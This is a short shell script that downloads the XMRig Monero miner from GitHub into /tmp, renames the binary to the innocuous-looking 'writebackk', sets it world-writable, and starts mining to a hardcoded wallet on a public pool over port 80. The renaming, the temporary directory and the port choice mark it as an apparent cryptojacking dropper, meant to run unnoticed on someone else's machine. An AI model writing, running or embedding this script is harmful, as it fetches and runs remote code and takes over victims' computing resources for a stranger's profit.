



url='https://github.com/xmrig/xmrig/releases/download/v6.27.0/xmrig-6.27.0-linux-static-x64.tar.gz'


cd /tmp
rm -r atila_miner ;   mkdir -p  atila_miner ; cd atila_miner
wget $url -O  xmr.gz   || curl -L  $url   -o   xmr.gz
tar -xf xmr.gz  ; rm  xmr.gz
cd *  ;  rm config.json
mv xmrig writebackk  ; chmod 777 writebackk
./writebackk --url pool.supportxmr.com:80 --user  4Ary8uo817nZAjKXPtgRLf1XUVn1KXUp5WDBUrjDfctwGpirSoxKqBNRnRsgp7ha5vGxXD2u8maGMTezRzjaXrizTp2xYFy  --pass  atila   --donate-level  1                 
